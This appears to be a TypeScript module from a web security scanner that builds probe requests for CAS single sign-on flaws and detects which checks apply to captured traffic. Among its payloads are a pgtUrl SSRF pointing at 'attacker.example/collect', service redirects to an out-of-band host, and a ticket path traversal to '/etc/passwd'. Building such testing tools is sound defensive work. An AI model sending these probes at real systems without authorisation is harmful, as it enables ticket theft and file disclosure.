import type { ComposeRequest, Transaction } from '../../model'
import { withPath } from '../../bypass'

export type CasSubmodule =
    | 'cas.ticket-replay'
    | 'cas.long-lived-ticket'
    | 'cas.login-csrf'
    | 'cas.service-path-traversal'
    | 'cas.service-origin-change'
    | 'cas.pgturl-ssrf'
    | 'cas.ticket-path-traversal'
    | 'cas.renew-ignored'
    | 'cas.gateway-leaks-auth'
    | 'cas.ticket-validation-no-tls'

export const CAS_SUBMODULES: CasSubmodule[] = [
    'cas.ticket-replay',
    'cas.long-lived-ticket',
    'cas.login-csrf',
    'cas.service-path-traversal',
    'cas.service-origin-change',
    'cas.pgturl-ssrf',
    'cas.ticket-path-traversal',
    'cas.renew-ignored',
    'cas.gateway-leaks-auth',
    'cas.ticket-validation-no-tls'
]

export function casVariants(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [
        ['CAS: service ticket', withPath(request, `${base}?ticket=ST-fake`)],
        ['CAS: renew', withPath(request, `${base}?ticket=ST-fake&renew=true`)]
    ]
}

export function casTicketReplay(request: ComposeRequest): [string, ComposeRequest][] {
    // Replay: preserve ticket verbatim
    return [['CAS: ticket replay', request]]
}

export function casLongLivedTicket(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [['CAS: long-lived ticket', withPath(request, `${base}?ticket=ST-longlived&renew=true`)]]
}

export function casLoginCsrf(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [['CAS: login CSRF', withPath(request, `${base}?service=https://{{OUT-OF-BAND}}`)]]
}

export function casServicePathTraversal(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [
        [
            'CAS: service path traversal',
            withPath(request, `${base}?service=https://example.com/../admin`)
        ]
    ]
}

export function casServiceOriginChange(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [
        [
            'CAS: service origin change',
            withPath(request, `${base}?service=https://{{OUT-OF-BAND}}/cb`)
        ]
    ]
}

export function casPgtUrlSsrf(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [
        ['CAS: pgtUrl SSRF', withPath(request, `${base}?pgtUrl=https://attacker.example/collect`)]
    ]
}

export function casTicketPathTraversal(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [['CAS: ticket path traversal', withPath(request, `${base}?ticket=../../etc/passwd`)]]
}

export function casRenewIgnored(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [['CAS: renew ignored', withPath(request, `${base}?ticket=ST-fake&renew=true`)]]
}

export function casGatewayLeaksAuth(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [['CAS: gateway leaks auth', withPath(request, `${base}?gateway=true`)]]
}

export function casTicketValidationNoTls(request: ComposeRequest): [string, ComposeRequest][] {
    const url = request.url.replace(/^https:/i, 'http:')
    return [['CAS: ticket validation without TLS', { ...request, url }]]
}

export function categorizedCasVariants(
    request: ComposeRequest,
    module: 'cas' | CasSubmodule,
    enabledTests: Set<string>
): [string, ComposeRequest][] {
    const variants: [string, ComposeRequest][] = []
    const is = (sub: CasSubmodule) => module === 'cas' || module === sub
    const allEnabled = module === 'cas'
    const check = (sub: CasSubmodule) => allEnabled || enabledTests.has(sub)

    const dispatch: [CasSubmodule, () => [string, ComposeRequest][]][] = [
        ['cas.ticket-replay', () => casTicketReplay(request)],
        ['cas.long-lived-ticket', () => casLongLivedTicket(request)],
        ['cas.login-csrf', () => casLoginCsrf(request)],
        ['cas.service-path-traversal', () => casServicePathTraversal(request)],
        ['cas.service-origin-change', () => casServiceOriginChange(request)],
        ['cas.pgturl-ssrf', () => casPgtUrlSsrf(request)],
        ['cas.ticket-path-traversal', () => casTicketPathTraversal(request)],
        ['cas.renew-ignored', () => casRenewIgnored(request)],
        ['cas.gateway-leaks-auth', () => casGatewayLeaksAuth(request)],
        ['cas.ticket-validation-no-tls', () => casTicketValidationNoTls(request)]
    ]

    for (const [sub, fn] of dispatch) {
        if (is(sub) && check(sub)) {
            for (const v of fn()) variants.push(v)
        }
    }
    return variants
}

/** Detect which CAS submodules apply to a captured transaction. */
export function detectCasSubmodules(t: Transaction): string[] {
    const subs: string[] = []
    const url = t.url?.toLowerCase() ?? ''
    const body = `${t.requestBody ?? ''}\n${t.responseBody ?? ''}`

    const hasCas = /[?&]ticket=/.test(url) || /cas/i.test(url)
    if (!hasCas) return subs

    if (/ticket=.*ticket=/i.test(url)) subs.push('cas.ticket-replay')
    if (/ticket=.*ST-[0-9]+/.test(url) && /expires|valid/.test(body) === false)
        subs.push('cas.long-lived-ticket')
    if (/login/i.test(url) && /csrf|token/.test(body) === false) subs.push('cas.login-csrf')
    if (/service=.*\.\./i.test(url)) subs.push('cas.service-path-traversal')
    if (/service=https?:\/\/[^&]+/i.test(url) === false && /service=/.test(url))
        subs.push('cas.service-origin-change')
    if (/pgtUrl/i.test(url) || /pgtUrl=/.test(body)) subs.push('cas.pgturl-ssrf')
    if (/ticket=.*\.\./i.test(url)) subs.push('cas.ticket-path-traversal')
    if (/renew/i.test(url) === false) subs.push('cas.renew-ignored')
    if (/gateway/i.test(url)) subs.push('cas.gateway-leaks-auth')
    if (t.scheme !== 'https') subs.push('cas.ticket-validation-no-tls')
    return subs
}
